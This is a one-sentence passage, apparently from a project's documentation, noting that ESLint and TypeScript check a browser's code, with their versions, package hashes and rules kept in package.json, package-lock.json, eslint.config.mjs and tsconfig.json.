  so do ESLint and TypeScript, which read the browser's code (`tests/eslint/`: their versions in `package.json`, every package's hash in `package-lock.json`, their rules in `eslint.config.mjs` and `tsconfig.json`).
